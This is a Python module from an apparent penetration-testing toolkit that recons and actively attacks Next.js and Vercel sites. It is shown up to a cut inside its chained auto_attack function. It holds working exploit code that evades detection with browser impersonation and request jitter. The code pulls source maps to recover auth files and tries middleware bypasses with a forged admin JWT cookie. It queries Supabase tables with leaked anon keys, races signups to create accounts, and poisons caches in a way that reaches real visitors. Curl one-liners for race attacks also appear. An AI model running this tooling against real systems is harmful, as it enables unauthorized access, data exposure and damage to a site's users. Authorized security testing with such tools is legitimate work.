"""Next.js / Vercel-specific recon + auth/route bypass probing (scope-locked, tunneled).

Covers the framework-specific checks the generic tools don't: the Next.js build-ID and the
/_next/data RSC endpoints, NextAuth (/api/auth/*) endpoints, Vercel deployment artifacts,
client-side auth-SDK key exposure (Supabase/Firebase), API routes that skip page-level
middleware, and a READ-ONLY IDOR id-sweep. Every request goes through safehttp
(Chrome-impersonated, IP-pinned, tunneled) and every URL is scope-checked. It does NOT run
the destructive signup-race -- do that manually with http_request if wanted.
"""
import re
from urllib.parse import urlparse

from .. import safehttp, stealth
from ..config import HTTP_TIMEOUT
from ..scope_guard import OutOfScope, check

_PROTECTED = ["/dashboard", "/home", "/app", "/account", "/settings", "/admin", "/profile"]
_NEXTAUTH = ["/api/auth/session", "/api/auth/providers", "/api/auth/csrf", "/api/auth/signin"]
_API_ROUTES = ["/api/user", "/api/me", "/api/account", "/api/users", "/api/v1/users", "/api/profile"]
_VERCEL = ["/.vercel/insights", "/manifest.json", "/robots.txt", "/sitemap.xml"]
_CHUNK_RE = re.compile(r"/_next/static/chunks/[^\"'\s<>]+\.js")
_BUILDID_JSON_RE = re.compile(r"\"buildId\"\s*:\s*\"([^\"]+)\"")
_BUILDID_PATH_RE = re.compile(r"/_next/static/([^/\"']+)/(?:_buildManifest|_ssgManifest)")
_SUPABASE_RE = re.compile(r"https://([a-z0-9]{16,})\.supabase\.co")
_ANONKEY_RE = re.compile(r"eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}")
_ROUTE_RE = re.compile(r'"(/[A-Za-z0-9_./\[\]-]{1,60})"')


def _base(target: str) -> str:
    u = urlparse(target if "://" in target else "http://" + target)
    return (u.scheme or "https") + "://" + u.netloc


def _get(c, url, follow=False, hdr=None):
    try:
        check(url)
    except OutOfScope:
        return None
    try:
        stealth.jitter()
        return c.get(url, follow_redirects=follow, headers=hdr)
    except Exception:
        return None


def nextjs_recon(target: str) -> dict:
    """Next.js/Vercel-aware recon: build-ID + /_next/data RSC endpoints, NextAuth endpoints,
    Vercel artifacts, client auth-SDK key exposure, API routes, read-only IDOR sweep.
    Scope-locked, tunneled, read-only (no destructive signup-race)."""
    check(target)
    base = _base(target)
    out = {"base": base}
    with safehttp.client(target, timeout=HTTP_TIMEOUT, follow_redirects=False, headers=stealth.headers()) as c:
        html = ""
        root_resp = None
        for p in ("/", "/login"):
            r = _get(c, base + p, follow=True)
            if r is not None:
                if root_resp is None:
                    root_resp = r
                if r.text:
                    html += r.text
        m = _BUILDID_JSON_RE.search(html) or _BUILDID_PATH_RE.search(html)
        bid = m.group(1) if m else None
        chunks = sorted(set(_CHUNK_RE.findall(html)))[:8]
        bundle = html
        for ch in chunks[:3]:
            r = _get(c, base + ch, follow=True)
            if r is not None:
                bundle += r.text[:200000]
        stack = [name for name, needle in (("NextAuth", "/api/auth/"), ("Supabase", "supabase.co"),
                 ("Firebase", "firebaseapp.com"), ("Clerk", "clerk."), ("Auth0", "auth0.com"))
                 if needle in bundle]
        supa = sorted(set(_SUPABASE_RE.findall(bundle)))[:5]
        anon = list(set(_ANONKEY_RE.findall(bundle)))[:3]
        if not bid:
            for seg in re.findall(r"/_next/static/([A-Za-z0-9_-]{6,})/", bundle):
                if seg not in ("chunks", "css", "media", "runtime"):
                    bid = seg
                    break
        out["router"] = "app" if "__next_f" in bundle else ("pages" if "__NEXT_DATA__" in bundle else "unknown")
        out["build_id"] = bid
        out["js_chunks"] = chunks
        out["auth_stack_hints"] = stack
        if supa:
            out["supabase_project_refs"] = supa
        if anon:
            out["client_jwt_keys_in_bundle"] = [k[:24] + "...(redacted)" for k in anon]
            out["keys_note"] = "JWT-like key(s) in the client bundle (e.g. Supabase anon key). Review scope/RLS."

        na = []
        for p in _NEXTAUTH:
            r = _get(c, base + p)
            if r is not None and r.status_code < 500:
                na.append({"path": p, "status": r.status_code, "len": len(r.content),
                           "ctype": r.headers.get("content-type", "")[:30]})
        out["nextauth_endpoints"] = na

        rsc = []
        if bid:
            for page in _PROTECTED:
                r = _get(c, base + "/_next/data/" + bid + page + ".json")
                if r is not None:
                    rsc.append({"page": page, "status": r.status_code, "len": len(r.content),
                                "served_data": r.status_code == 200 and len(r.content) > 2})
        out["next_data_rsc"] = rsc

        pages = []
        for page in _PROTECTED:
            r = _get(c, base + page)
            if r is not None:
                pages.append({"page": page, "status": r.status_code, "len": len(r.content)})
        out["protected_pages_direct"] = pages

        rsc_app = []
        if out.get("router") == "app":
            direct = {x["page"]: x["status"] for x in pages}
            for page in _PROTECTED:
                r = _get(c, base + page, hdr={"RSC": "1", "Next-Router-Prefetch": "1", "x-nextjs-data": "1"})
                if r is None:
                    continue
                ct = r.headers.get("content-type", "")
                flight = "x-component" in ct or (r.status_code == 200 and r.content[:8].lstrip().startswith((b"0:", b"1:", b"2:", b"3:")))
                bypass = r.status_code == 200 and direct.get(page) in (301, 302, 303, 307, 308)
                rsc_app.append({"page": page, "status": r.status_code, "ctype": ct[:30],
                                "flight": bool(flight), "redirect_bypass": bool(bypass)})
        out["rsc_app_router"] = rsc_app

        apis = []
        for p in _API_ROUTES:
            r = _get(c, base + p)
            if r is not None and r.status_code < 500:
                apis.append({"path": p, "status": r.status_code, "len": len(r.content),
                             "ctype": r.headers.get("content-type", "")[:30]})
        out["api_routes"] = apis

        arts = []
        for p in _VERCEL:
            r = _get(c, base + p)
            if r is not None and r.status_code < 400:
                arts.append({"path": p, "status": r.status_code})
        out["vercel_artifacts"] = arts

        idor_base = None
        for a in apis:
            if "json" in a.get("ctype", "") and a["status"] in (200, 401, 403):
                idor_base = a["path"].rstrip("/")
                break
        if idor_base:
            seq = []
            for i in (1, 2, 3):
                r = _get(c, base + idor_base + "/" + str(i))
                if r is not None:
                    seq.append({"id": i, "status": r.status_code, "len": len(r.content)})
            out["idor_sweep"] = {"endpoint": idor_base + "/{id}", "probe": seq,
                                 "note": "read-only ids 1-3; diff status/len for missing object-level authz (BOLA/IDOR)"}
        else:
            out["idor_sweep"] = None

        # ---- Level-2: source maps, build manifests, middleware probe, edge/cookie headers ----
        smaps = []
        for ch in chunks[:6]:
            r = _get(c, base + ch + ".map", follow=True)
            if r is not None and r.status_code == 200 and r.content[:1] in (b"{", b"["):
                smaps.append({"map": ch + ".map", "bytes": len(r.content)})
        out["source_maps_exposed"] = smaps
        if smaps:
            out["source_map_note"] = "Source maps served -- original TS/JSX (middleware, auth, env names) is recoverable. Strip .map / disable productionBrowserSourceMaps on deploy."

        manifests, routes = [], set()
        if bid:
            for mf in ("_buildManifest.js", "app-pages-manifest.json", "_ssgManifest.js"):
                r = _get(c, base + "/_next/static/" + bid + "/" + mf, follow=True)
                if r is not None and r.status_code == 200:
                    manifests.append({"file": mf, "bytes": len(r.content)})
                    for mm in _ROUTE_RE.findall(r.text[:200000]):
                        if not mm.startswith("/_next"):
                            routes.add(mm)
        out["build_manifests"] = manifests
        if routes:
            out["routes_from_manifest"] = sorted(routes)[:60]

        mw = []
        for page in ("/dashboard", "/admin"):
            base_status = next((x["status"] for x in pages if x["page"] == page), None)
            variants = (("double_slash", base + "/" + page), ("dot_slash", base + "/." + page),
                        ("trailing_pct2f", base + page + "%2f"), ("options", base + page),
                        ("auth_header", base + page))
            for label, u in variants:
                if label == "options":
                    try:
                        check(u)
                        stealth.jitter()
                        r = c.request("OPTIONS", u, follow_redirects=False)
                    except Exception:
                        r = None
                elif label == "auth_header":
                    r = _get(c, u, hdr={"authorization": "Bearer eyJ.fake.sig"})
                else:
                    r = _get(c, u)
                if r is not None:
                    mw.append({"page": page, "variant": label, "status": r.status_code,
                               "possible_bypass": bool(base_status in (301, 302, 303, 307, 308) and r.status_code == 200)})
        out["middleware_probe"] = mw

        vh, cookie_scope = {}, []
        if root_resp is not None:
            H = root_resp.headers
            for h in ("x-vercel-id", "x-vercel-cache", "x-matched-path", "age", "cache-control", "x-dynamic-stale", "server"):
                v = H.get(h)
                if v:
                    vh[h] = v[:120]
            vid = vh.get("x-vercel-id", "")
            if "::" in vid:
                vh["edge_region"] = vid.split("::", 1)[0]
            try:
                sc = H.get_list("set-cookie")
            except Exception:
                sc = [H.get("set-cookie")] if H.get("set-cookie") else []
            for ck in sc:
                if not ck:
                    continue
                dom = ""
                for part in ck.split(";"):
                    if part.strip().lower().startswith("domain="):
                        dom = part.split("=", 1)[1].strip()
                cookie_scope.append({"cookie": ck.split("=", 1)[0], "domain": dom,
                                     "shared_scope": bool(dom.endswith("vercel.app") and dom.lstrip(".").count(".") == 2)})
        out["vercel_headers"] = vh
        out["cookie_scope"] = cookie_scope

        _host = urlparse(base).netloc
        _slug = _host.split(".vercel.app")[0] if _host.endswith(".vercel.app") else _host
        out["manual_followups"] = {
            "note": "NOT run automatically -- other hosts are out of scope and/or these are destructive. Add any host to scope.yaml first.",
            "preview_deployments": [_slug + "-git-main.vercel.app", _slug + "-git-dev.vercel.app", _slug + "-<hash>.vercel.app"],
            "cache_poisoning": "DESTRUCTIVE (hits real users): resend " + base + "/login with x-vercel-prerendered:1 + a forged Cookie, then fetch without the cookie.",
            "auth_timing_race": "GET " + base + "/dashboard x50 concurrent with a forged session cookie; any 200 = middleware race.",
            "cold_start_race": "seq 1 20 | xargs -P20 curl -s -o /dev/null -w '%{http_code} %{time_total}' " + base + "/api/session -- a fast/early hit may skip auth.",
            "vercel_internal_api": "api.vercel.com (out of scope, needs a leaked token): list deployments / read deploy config from team+project id.",
            "exhaustive_method_path_bypass": "run the nomore403 tool on " + base + "/dashboard for full verb/path/header 403-bypass coverage.",
        }
    out["verdict"] = "review"
    out["skipped"] = "see manual_followups for out-of-scope/destructive methods (preview hosts, cache poisoning, timing races, Vercel internal API)"
    return out

# ---- signup-race (Section 5): automated (fire) + manual (plan, sends nothing) ----
import json as _json
import secrets as _secrets

_SIGNUP_PATHS = ["/api/auth/register", "/api/auth/signup", "/api/register", "/api/signup",
                 "/api/users", "/api/user", "/api/v1/auth/register", "/api/v1/signup",
                 "/register", "/signup"]


def _discover_signup(c, base):
    hits = []
    for p in _SIGNUP_PATHS:
        r = _get(c, base + p)
        if r is not None and r.status_code != 404:
            hits.append({"path": p, "status": r.status_code, "allow": r.headers.get("allow", "")[:40]})
    return hits


def signup_race(target: str, endpoint: str = "", body=None, count: int = 15, fire: bool = False) -> dict:
    """Signup race-condition test. fire=False (manual): discover the signup endpoint and
    return the exact concurrent-POST recipe -- SENDS NOTHING. fire=True (automated): fire
    `count` concurrent POSTs with the SAME identity behind a barrier; 2+ accepted means the
    uniqueness check didn't hold under concurrency (duplicate-account race). Scope-locked,
    tunneled, count capped at 50. fire=True CREATES accounts on the target."""
    check(target)
    base = _base(target)
    try:
        count = max(1, min(int(count or 15), 50))
    except (TypeError, ValueError):
        count = 15
    out = {"base": base, "fire": bool(fire), "count": count}
    with safehttp.client(target, timeout=HTTP_TIMEOUT, follow_redirects=False, headers=stealth.headers()) as c:
        discovered = _discover_signup(c, base)
        out["discovered_endpoints"] = discovered
        ep = (endpoint or "").strip() or (discovered[0]["path"] if discovered else "/api/auth/register")
        out["endpoint"] = ep
        url = base + ep
        if not body:
            tok = "race" + _secrets.token_hex(4)
            body = {"email": tok + "@example.com", "password": "R4ce!" + tok, "name": tok}
        out["body_identity"] = {k: ("***" if "pass" in k.lower() else v) for k, v in body.items()}
        if not fire:
            out["mode"] = "manual -- nothing was sent"
            out["recipe"] = {"method": "POST", "url": url, "content_type": "application/json",
                             "json_body": body, "fire_n_concurrently": count,
                             "win_condition": "2+ of the concurrent POSTs accepted (200/201) for this one identity => uniqueness race (duplicate accounts)"}
            out["curl"] = ("seq %d | xargs -P%d -I_ curl -s -o /dev/null -w '%%{http_code}\\n' "
                           "-X POST %s -H 'content-type: application/json' -d '%s'"
                           % (count, count, url, _json.dumps(body)))
            return out
        import threading
        from concurrent.futures import ThreadPoolExecutor
        barrier = threading.Barrier(count)
        results = [None] * count

        def _one(i):
            try:
                barrier.wait(timeout=20)
            except Exception:
                pass
            try:
                check(url)
                r = safehttp.post(url, timeout=HTTP_TIMEOUT, follow_redirects=False, json=body,
                                  headers=stealth.headers({"content-type": "application/json"}))
                results[i] = {"status": r.status_code, "len": len(r.content)}
            except OutOfScope:
                results[i] = {"error": "OutOfScope"}
            except Exception as e:
                results[i] = {"error": e.__class__.__name__}

        with ThreadPoolExecutor(max_workers=count) as ex:
            list(ex.map(_one, range(count)))
        out["results"] = results
        ok = sum(1 for x in results if x and isinstance(x.get("status"), int) and x["status"] in (200, 201))
        out["accepted_count"] = ok
        out["verdict"] = "possible-race-win" if ok >= 2 else "review"
        out["note"] = ("2+ concurrent requests with the SAME identity were accepted -- the "
                       "uniqueness check may not hold under concurrency (duplicate-account race). "
                       "Confirm in the app's user table." if ok >= 2
                       else "At most one creation succeeded; no obvious uniqueness race on this endpoint.")
    return out

# ===== Level-2 standalone tools (one button each) -- scope-locked, tunneled =====
import time as _time
import threading as _threading
from concurrent.futures import ThreadPoolExecutor as _Pool

_MW_PAGES = ["/dashboard", "/admin", "/account", "/settings"]
_PRJ_RE = re.compile(r"(prj_[A-Za-z0-9]{16,}|team_[A-Za-z0-9]{16,}|dpl_[A-Za-z0-9]{16,})")
_IDKEY_RE = re.compile(r"\"(?:teamId|projectId|deploymentId|orgId)\"\s*:\s*\"([^\"]{6,60})\"")


def _c(target):
    return safehttp.client(target, timeout=HTTP_TIMEOUT, follow_redirects=False, headers=stealth.headers())


def _landing(c, base):
    html, root = "", None
    for p in ("/", "/login"):
        r = _get(c, base + p, follow=True)
        if r is not None:
            if root is None:
                root = r
            if r.text:
                html += r.text
    return html, root


def _buildid(html):
    m = _BUILDID_JSON_RE.search(html) or _BUILDID_PATH_RE.search(html)
    if m:
        return m.group(1)
    for seg in re.findall(r"/_next/static/([A-Za-z0-9_-]{6,})/", html):
        if seg not in ("chunks", "css", "media", "runtime"):
            return seg
    return None


def source_map_scan(target: str) -> dict:
    """Probe <chunk>.js.map for every JS chunk. 200 map w/ sourcesContent = source recoverable."""
    check(target)
    base = _base(target)
    out = {"base": base}
    with _c(target) as c:
        html, _ = _landing(c, base)
        chunks = sorted(set(_CHUNK_RE.findall(html)))[:20]
        exposed = []
        for ch in chunks:
            r = _get(c, base + ch + ".map", follow=True)
            if r is not None and r.status_code == 200 and r.content[:1] in (b"{", b"["):
                exposed.append({"map": ch + ".map", "bytes": len(r.content),
                                "sources_content": '"sourcesContent"' in r.text[:6000]})
        out["chunks_checked"] = len(chunks)
        out["source_maps_exposed"] = exposed
        out["verdict"] = "exposed" if exposed else "clean"
        if exposed:
            out["note"] = "Original source recoverable. Strip .map / disable productionBrowserSourceMaps."
    return out


def build_manifest_enum(target: str) -> dict:
    """buildId -> _buildManifest/app-pages-manifest -> enumerate every route (unlinked included)."""
    check(target)
    base = _base(target)
    out = {"base": base}
    with _c(target) as c:
        html, _ = _landing(c, base)
        bid = _buildid(html)
        out["build_id"] = bid
        if not bid:
            out["verdict"] = "no-buildid"
            out["note"] = "App Router without an exposed buildId -- manifest route-enum not available here."
            return out
        manifests, routes = [], set()
        for mf in ("_buildManifest.js", "app-pages-manifest.json", "_ssgManifest.js", "app-build-manifest.json"):
            r = _get(c, base + "/_next/static/" + bid + "/" + mf, follow=True)
            if r is not None and r.status_code == 200:
                manifests.append({"file": mf, "bytes": len(r.content)})
                for mm in _ROUTE_RE.findall(r.text[:300000]):
                    if not mm.startswith("/_next"):
                        routes.add(mm)
        out["manifests"] = manifests
        out["routes"] = sorted(routes)[:120]
        out["verdict"] = "enumerated" if routes else "review"
    return out

def middleware_bypass(target: str, path: str = "") -> dict:
    """Per route: path-normalization (//, /., trailing /, %2f, ;), method (OPTIONS/HEAD),
    forged auth header, XFF. Flags 200 where the clean GET was gated. nomore403 for exhaustive."""
    check(target)
    base = _base(target)
    pages = [path.strip()] if path and path.strip() else _MW_PAGES
    out = {"base": base}
    res = []
    with _c(target) as c:
        for page in pages:
            clean = _get(c, base + page)
            cs = clean.status_code if clean is not None else None
            variants = (("direct", base + page), ("double_slash", base + "/" + page),
                        ("dot_slash", base + "/." + page), ("trailing_slash", base + page + "/"),
                        ("trailing_pct2f", base + page + "%2f"), ("semicolon", base + page + ";"),
                        ("options", base + page), ("head", base + page),
                        ("auth_header", base + page), ("xff", base + page))
            for label, u in variants:
                if label in ("options", "head"):
                    try:
                        check(u)
                        stealth.jitter()
                        r = c.request(label.upper(), u, follow_redirects=False)
                    except Exception:
                        r = None
                elif label == "auth_header":
                    r = _get(c, u, hdr={"authorization": "Bearer eyJ.fake.sig"})
                elif label == "xff":
                    r = _get(c, u, hdr={"x-forwarded-for": "127.0.0.1", "x-forwarded-host": "localhost"})
                else:
                    r = _get(c, u)
                if r is not None:
                    res.append({"page": page, "variant": label, "status": r.status_code,
                                "possible_bypass": bool(cs in (301, 302, 303, 307, 308, 401, 403) and r.status_code == 200 and label != "direct")})
    out["probes"] = res
    out["possible_bypasses"] = [x for x in res if x["possible_bypass"]]
    out["verdict"] = "bypass-found" if out["possible_bypasses"] else "holds"
    out["note"] = "Light native probe; run nomore403 for exhaustive verb/path/header bypass."
    return out


def cache_probe(target: str) -> dict:
    """DETECT cache-poisoning viability: unkeyed header (X-Forwarded-Host) reflected AND
    cacheable? Unique cache-buster so it never touches the real key. Does NOT poison."""
    check(target)
    base = _base(target)
    canary = _secrets.token_hex(8)
    out = {"base": base}
    with _c(target) as c:
        r = _get(c, base + "/?cb=" + _secrets.token_hex(4), follow=False,
                 hdr={"x-forwarded-host": canary + ".example", "x-forwarded-scheme": "nothttps"})
        if r is None:
            out["verdict"] = "no-response"
            return out
        cc = r.headers.get("cache-control", "")
        reflected = canary in (r.text[:120000] if r.text else "") or canary in r.headers.get("location", "")
        cacheable = not any(k in cc.lower() for k in ("no-store", "private", "no-cache"))
        out["cache_control"] = cc[:120]
        out["x_vercel_cache"] = r.headers.get("x-vercel-cache", "")
        out["unkeyed_header_reflected"] = bool(reflected)
        out["cacheable"] = bool(cacheable)
        out["poisoning_viable"] = bool(reflected and cacheable)
        out["verdict"] = "viable" if out["poisoning_viable"] else "not-viable"
        out["note"] = ("Reflected unkeyed header AND cacheable -> poisoning may be possible; confirm by hand."
                       if out["poisoning_viable"] else
                       "Not cacheable or no reflection -> cache poisoning not viable here.")
        out["detection_only"] = "DETECTION only. Poisoning serves forged content to real visitors -- run by hand if you accept the impact."
    return out


def _race(url, count, hdr):
    count = max(1, min(count, 50))
    barrier = _threading.Barrier(count)
    results = [None] * count

    def _one(i):
        try:
            barrier.wait(timeout=20)
        except Exception:
            pass
        try:
            check(url)
            t = _time.perf_counter()
            r = safehttp.get(url, timeout=HTTP_TIMEOUT, follow_redirects=False, headers=stealth.headers(hdr))
            results[i] = {"status": r.status_code, "ms": round((_time.perf_counter() - t) * 1000), "len": len(r.content)}
        except OutOfScope:
            results[i] = {"error": "OutOfScope"}
        except Exception as e:
            results[i] = {"error": e.__class__.__name__}
    with _Pool(max_workers=count) as ex:
        list(ex.map(_one, range(count)))
    return results

def auth_race(target: str, path: str = "/dashboard", cookie: str = "", count: int = 30) -> dict:
    """Fire `count` concurrent GETs at a protected route with a forged (or supplied) cookie;
    any 200 = auth middleware lost a race. Read-only GETs, capped 50, scope-locked."""
    check(target)
    base = _base(target)
    try:
        count = int(count or 30)
    except (TypeError, ValueError):
        count = 30
    url = base + (path.strip() or "/dashboard")
    check(url)
    forged = not cookie
    hdr = {"cookie": cookie if cookie else "session=eyJhbGciOiJIUzI1NiJ9.eyJyb2xlIjoiYWRtaW4ifQ.fake"}
    results = _race(url, count, hdr)
    got = [x for x in results if x and x.get("status") == 200]
    return {"base": base, "url": url, "count": max(1, min(count, 50)), "forged_cookie": forged,
            "results": results, "bypass_count": len(got),
            "verdict": "possible-bypass" if got else "holds",
            "note": ("A concurrent request with a forged cookie returned 200 -- middleware auth race; verify."
                     if got else "No request slipped through; the auth gate holds under concurrency.")}


def coldstart_race(target: str, path: str = "/api/session", count: int = 20) -> dict:
    """Fire `count` concurrent GETs at an API route; compare status + timing across the cold/warm
    window. Mixed statuses can mean auth isn't loaded on cold start. Read-only, capped 50."""
    check(target)
    base = _base(target)
    try:
        count = int(count or 20)
    except (TypeError, ValueError):
        count = 20
    url = base + (path.strip() or "/api/session")
    check(url)
    results = _race(url, count, {})
    oks = [x for x in results if x and isinstance(x.get("ms"), int)]
    out = {"base": base, "url": url, "count": max(1, min(count, 50)), "results": results}
    if oks:
        ms = [x["ms"] for x in oks]
        statuses = sorted(set(x["status"] for x in oks))
        out["ms_min"], out["ms_max"], out["statuses"] = min(ms), max(ms), statuses
        out["verdict"] = "anomaly" if len(statuses) > 1 else "uniform"
        out["note"] = ("Mixed statuses across cold/warm window -- auth may not be loaded on cold start; verify."
                       if len(statuses) > 1 else "Uniform responses; no cold-start auth gap seen.")
    else:
        out["verdict"] = "no-response"
    return out


def preview_enum(target: str, extra: str = "") -> dict:
    """Derive *-git-main/*-git-dev preview hosts (+ any you add) and probe /dashboard. Preview
    hosts are SEPARATE scope entries -- any not in scope.yaml are refused, not sent."""
    check(target)
    base = _base(target)
    host = urlparse(base).netloc
    slug = host.split(".vercel.app")[0] if host.endswith(".vercel.app") else host
    cands = [slug + "-git-main.vercel.app", slug + "-git-dev.vercel.app", slug + "-git-staging.vercel.app"]
    if extra:
        cands += [h.strip() for h in extra.split(",") if h.strip()]
    checked = []
    for cand in cands:
        u = "https://" + cand + "/dashboard"
        try:
            check(u)
        except OutOfScope:
            checked.append({"host": cand, "result": "refused -- add to scope.yaml to scan"})
            continue
        try:
            r = safehttp.get(u, timeout=HTTP_TIMEOUT, follow_redirects=False, headers=stealth.headers())
            checked.append({"host": cand, "status": r.status_code, "len": len(r.content)})
        except Exception as e:
            checked.append({"host": cand, "error": e.__class__.__name__})
    return {"base": base, "candidates": cands, "checked": checked,
            "note": "Previews are separate scope entries; 'refused' ones must be added to scope.yaml first. 200 where prod redirects = weaker auth + shared *.vercel.app cookie scope."}


def vercel_ids(target: str) -> dict:
    """Extract Vercel team/project/deployment IDs from the bundle + x-vercel-id. The api.vercel.com
    calls they feed are OUT OF SCOPE and need a leaked token -- run those by hand."""
    check(target)
    base = _base(target)
    out = {"base": base}
    with _c(target) as c:
        html, root = _landing(c, base)
        bundle = html
        for ch in sorted(set(_CHUNK_RE.findall(html)))[:4]:
            r = _get(c, base + ch, follow=True)
            if r is not None:
                bundle += r.text[:150000]
        ids = set(_PRJ_RE.findall(bundle)) | set(_IDKEY_RE.findall(bundle))
        out["ids_in_bundle"] = sorted(ids)[:20]
        if root is not None:
            out["x_vercel_id"] = root.headers.get("x-vercel-id", "")[:120]
        out["verdict"] = "ids-found" if ids else "none"
        out["note"] = "These feed api.vercel.com (OUT OF SCOPE, needs a leaked token) -- run those calls by hand."
    return out


def vercel_suite(target: str) -> dict:
    """BATCH: runs the read-only Next.js/Vercel checks (recon, source maps, build manifest,
    middleware, cache, vercel ids) in one pass and returns each verdict + full detail. Excludes
    the fire/race tools and the out-of-scope preview enum. Scope-locked, tunneled."""
    check(target)
    out = {"base": _base(target), "summary": {}, "detail": {}}
    for name, fn in (("recon", nextjs_recon), ("source_maps", source_map_scan),
                     ("build_manifest", build_manifest_enum), ("middleware", middleware_bypass),
                     ("cache", cache_probe), ("vercel_ids", vercel_ids)):
        try:
            r = fn(target)
        except Exception as e:
            r = {"verdict": "error", "error": e.__class__.__name__}
        out["detail"][name] = r
        out["summary"][name] = r.get("verdict", "?")
    return out

# ===== ACTIVE exploitation tools (authorized in-scope target) -- scope-locked, tunneled =====
_HIDDEN_ROUTES = ["/admin", "/debug", "/test", "/test-user", "/internal", "/_debug", "/dev",
                  "/staging", "/api/admin", "/api/debug", "/api/internal", "/api/internal/flush",
                  "/api/health", "/api/metrics", "/api/users", "/api/user", "/api/me"]


def source_pull(target: str) -> dict:
    """ACTIVE: download every exposed <chunk>.js.map, parse it, and recover the original source
    file list -- flagging middleware/auth/env files + returning a snippet of each. Scope-locked."""
    check(target)
    base = _base(target)
    out = {"base": base}
    pulled, recovered = [], []
    with _c(target) as c:
        html, _ = _landing(c, base)
        for ch in sorted(set(_CHUNK_RE.findall(html)))[:20]:
            r = _get(c, base + ch + ".map", follow=True)
            if r is None or r.status_code != 200 or r.content[:1] != b"{":
                continue
            try:
                j = _json.loads(r.text)
            except Exception:
                continue
            srcs = j.get("sources", []) or []
            contents = j.get("sourcesContent") or []
            hot = [s for s in srcs if any(k in s.lower() for k in ("middleware", "auth", "login", "session", "admin", "env", "secret", "token"))]
            pulled.append({"map": ch + ".map", "files": len(srcs), "has_source": bool(contents), "hot_files": hot[:20]})
            for i, s in enumerate(srcs):
                if s in hot and i < len(contents) and contents[i]:
                    recovered.append({"file": s, "snippet": contents[i][:400]})
    out["maps_pulled"] = pulled
    out["recovered_source"] = recovered[:10]
    out["verdict"] = "source-exposed" if pulled else "clean"
    if not pulled:
        out["note"] = "No .js.map served -- original source not recoverable."
    return out


def route_probe(target: str, routes: str = "") -> dict:
    """ACTIVE: probe hidden/admin/debug routes + any from the build manifest + any you pass
    (comma-sep), unauthenticated. 200 = reachable without auth. Scope-locked, tunneled."""
    check(target)
    base = _base(target)
    want = list(_HIDDEN_ROUTES)
    if routes:
        want += [r.strip() if r.strip().startswith("/") else "/" + r.strip() for r in routes.split(",") if r.strip()]
    try:
        mf = build_manifest_enum(target).get("routes") or []
        want += mf
    except Exception:
        pass
    seen, uniq = set(), []
    for r in want:
        if r not in seen:
            seen.add(r)
            uniq.append(r)
    out = {"base": base}
    res = []
    with _c(target) as c:
        for rt in uniq[:80]:
            r = _get(c, base + rt)
            if r is not None:
                res.append({"route": rt, "status": r.status_code, "len": len(r.content),
                            "unauth_ok": r.status_code == 200, "ctype": r.headers.get("content-type", "")[:30]})
    out["routes_probed"] = len(res)
    out["unauth_reachable"] = [x for x in res if x["unauth_ok"]]
    out["all"] = res
    out["verdict"] = "unauth-routes-found" if out["unauth_reachable"] else "gated"
    return out


def supabase_probe(target: str) -> dict:
    """ACTIVE: if a Supabase URL + anon key are in the bundle, call the Supabase REST API with the
    key and report what tables/rows are readable (RLS check). The *.supabase.co host is a SEPARATE
    scope entry -- refused unless added to scope.yaml. Scope-locked, tunneled."""
    check(target)
    base = _base(target)
    out = {"base": base}
    with _c(target) as c:
        html, _ = _landing(c, base)
        bundle = html
        for ch in sorted(set(_CHUNK_RE.findall(html)))[:4]:
            r = _get(c, base + ch, follow=True)
            if r is not None:
                bundle += r.text[:150000]
    supa = sorted(set(_SUPABASE_RE.findall(bundle)))
    anon = list(set(_ANONKEY_RE.findall(bundle)))
    if not supa or not anon:
        out["verdict"] = "no-supabase"
        out["note"] = "No Supabase project ref + anon key found in the bundle."
        return out
    host = supa[0] + ".supabase.co"
    key = anon[0]
    out["supabase_host"] = host
    rest = "https://" + host + "/rest/v1/"
    try:
        check(rest)
    except OutOfScope:
        out["verdict"] = "out-of-scope"
        out["note"] = "Found anon key for " + host + " -- add that host to scope.yaml to actually query it."
        return out
    try:
        r = safehttp.get(rest + "?select=*", timeout=HTTP_TIMEOUT, follow_redirects=False,
                         headers=stealth.headers({"apikey": key, "authorization": "Bearer " + key}))
        out["status"] = r.status_code
        out["body_head"] = (r.text or "")[:800]
        out["verdict"] = "readable" if r.status_code == 200 else "gated"
        out["note"] = "200 with rows = anon role can read tables (RLS gap)." if r.status_code == 200 else "Anon key did not return data at the REST root."
    except Exception as e:
        out["verdict"] = "error"
        out["error"] = e.__class__.__name__
    return out

def cache_poison(target: str, header: str = "x-forwarded-host", value: str = "") -> dict:
    """ACTIVE + DESTRUCTIVE: send an unkeyed header (default X-Forwarded-Host) to the REAL cache
    key, then fetch clean and check if the injected value persists = cache poisoned. Scope-locked.
    Only safe on a target you own (poisons what other visitors would receive)."""
    check(target)
    base = _base(target)
    header = (header or "x-forwarded-host").strip().lower()
    inject = (value or _secrets.token_hex(6) + ".example").strip()
    out = {"base": base, "header": header, "injected": inject}
    with _c(target) as c:
        p = _get(c, base + "/", follow=False, hdr={header: inject})
        if p is None:
            out["verdict"] = "no-response"
            return out
        out["poison_request_status"] = p.status_code
        cc = p.headers.get("cache-control", "")
        out["cache_control"] = cc[:120]
        out["x_vercel_cache_poison"] = p.headers.get("x-vercel-cache", "")
        stealth.jitter()
        v = _get(c, base + "/", follow=False)
        if v is None:
            out["verdict"] = "no-verify-response"
            return out
        body = (v.text[:150000] if v.text else "") + v.headers.get("location", "")
        poisoned = inject in body
        out["verify_x_vercel_cache"] = v.headers.get("x-vercel-cache", "")
        out["poisoned"] = bool(poisoned)
        out["verdict"] = "POISONED" if poisoned else "not-vulnerable"
        out["note"] = ("Injected unkeyed value persisted into a clean fetch -- cache is poisoned (purge it)."
                       if poisoned else "Injected value did not persist (not cacheable / keyed / not reflected).")
    return out


def auto_attack(target: str) -> dict:
    """CHAINED ACTIVE RUN: recon, then auto-exploit every finding -- pull exposed source, probe
    hidden routes, query a found Supabase key, bypass probes, auth race, cache poison -- and
    return one report with a findings list. Scope-locked, tunneled. Authorized targets only."""
    check(target)
    base = _base(target)
    out = {"base": base, "summary": {}, "detail": {}, "findings": []}
    steps = (("recon", lambda: nextjs_recon(target)),
             ("source_pull", lambda: source_pull(target)),
             ("route_probe", lambda: route_probe(target)),
             ("supabase_probe", lambda: supabase_probe(target)),
             ("middleware_bypass", lambda: middleware_bypass(target)),
             ("cache_poison", lambda: cache_poison(target)),
             ("auth_race", lambda: auth_race(target, count=20)))
    for name, fn in steps:
        try:
            r = fn()
        except Exception as e:
            r = {"verdict": "error", "error": e.__class__.__name__}
        out["detail"][name] = r
        out["summary"][name] = r.get("verdict", "?")
    d = out["detail"]
    if d["source_pull"].get("verdict") == "source-exposed":
